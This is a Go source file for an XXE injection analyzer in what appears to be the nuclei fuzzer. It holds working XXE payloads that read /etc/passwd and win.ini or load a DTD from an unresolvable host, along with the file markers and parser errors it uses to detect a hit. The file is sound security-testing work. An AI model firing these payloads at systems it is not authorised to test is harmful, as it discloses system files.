// Package xxe implements an XML external entity (XXE) injection analyzer for
// the fuzzer.
//
// The analyzer replaces the fuzzed value with XML documents that declare an
// external entity, and reports a hit when the response shows that the entity
// was resolved: the contents of a well-known local file, a parser error that
// names the entity it could not load, or a marker the DTD defines being echoed
// back. Detection is in-band only — the entity is read from the response, not
// from an out-of-band callback — so it needs no infrastructure on the target
// side and a local server is enough to test it.
package xxe

import (
	"strconv"
	"strings"

	"github.com/projectdiscovery/nuclei/v3/pkg/fuzz/analyzers"
)

const analyzerName = "xxe"

// Analyzer implements the analyzers.Analyzer interface for XXE.
type Analyzer struct{}

var _ analyzers.Analyzer = &Analyzer{}

func init() {
	analyzers.RegisterAnalyzer(analyzerName, &Analyzer{})
}

func (a *Analyzer) Name() string {
	return analyzerName
}

func (a *Analyzer) ApplyInitialTransformation(data string, params map[string]interface{}) string {
	return analyzers.ApplyPayloadTransformations(data)
}

// xxeProbes are XML documents that declare an external entity. The first ones
// read a local file that exists on most systems, so the response itself carries
// the proof; the last ones ask for a host that cannot be resolved, which a
// parser reports in its error.
var xxeProbes = []string{
	// classic in-band file disclosure
	`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`,
	`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><r>&xxe;</r>`,
	// the entity in an attribute, which some parsers only resolve there
	`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r a="&xxe;"/>`,
	// a parameter entity, for parsers that only resolve those
	`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY % p SYSTEM "file:///etc/passwd"> %p;]><r/>`,
	// an unresolvable external DTD: a parser that resolves it reports the failure
	`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r SYSTEM "http://xxe-canary.invalid/xxe.dtd"><r/>`,
}

// fileMarkers are strings that only appear when a local file was read into the
// response: the passwd database and the Windows INI file the probes ask for.
var fileMarkers = []string{
	"root:x:0:0:",
	"root:*:0:0:",
	"daemon:x:1:1:",
	"; for 16-bit app support",
	"[fonts]",
	"[extensions]",
}

// parserErrors are the errors a parser reports when it tries and fails to load
// an external entity or DTD. A response carrying one of them proves the parser
// resolved the declaration rather than rejecting the document outright.
var parserErrors = []string{
	"failed to load external entity",
	"could not load external entity",
	"external entity",
	"unable to resolve external",
	"no protocol handler for",
	"doctype is not allowed",
	"entity 'xxe'",
	"entity \"xxe\"",
	"undefined entity",
}

// MatchXXE reports the evidence that an external entity was resolved, and
// whether the response carries any. It is exported and pure for unit-testing
// without a network.
func MatchXXE(body string) (string, bool) {
	if body == "" {
		return "", false
	}
	lower := strings.ToLower(body)
	for _, marker := range fileMarkers {
		if strings.Contains(body, marker) {
			return "a local file was read into the response (" + strconv.Quote(marker) + ")", true
		}
	}
	// A response that carries the declaration itself is the payload written
	// back, not the parser's answer: an application that echoes the document it
	// was sent would otherwise look like one that resolved the entity.
	if strings.Contains(body, "<!ENTITY") || strings.Contains(body, "<!DOCTYPE") {
		return "", false
	}
	for _, marker := range parserErrors {
		if strings.Contains(lower, marker) {
			return "the parser reported the external entity it was asked to load (" + strconv.Quote(marker) + ")", true
		}
	}
	return "", false
}

// Analyze replaces the fuzzed value with XXE payloads and reports whether the
// response shows an external entity was resolved.
func (a *Analyzer) Analyze(options *analyzers.Options) (bool, string, error) {
	if options == nil || options.FuzzGenerated.Component == nil || options.HttpClient == nil {
		return false, "", nil
	}
	gr := options.FuzzGenerated

	defer func() {
		_ = gr.Component.SetValue(gr.Key, gr.OriginalValue)
	}()

	// A response that already carries a file marker or a parser error before any
	// payload was sent says nothing about this request: the page may print its
	// own errors, or hold a copy of the file for other reasons.
	baselineBody, err := analyzers.SendValueAndReadBody(options, gr.OriginalValue)
	if err != nil {
		return false, "", err
	}
	if _, matched := MatchXXE(baselineBody); matched {
		return false, "", nil
	}

	for _, payload := range xxeProbes {
		body, err := analyzers.SendValueAndReadBody(options, payload)
		if err != nil {
			continue
		}
		if evidence, matched := MatchXXE(body); matched {
			return true, "xxe: " + evidence + " via payload " + strconv.Quote(payload), nil
		}
	}
	return false, "", nil
}
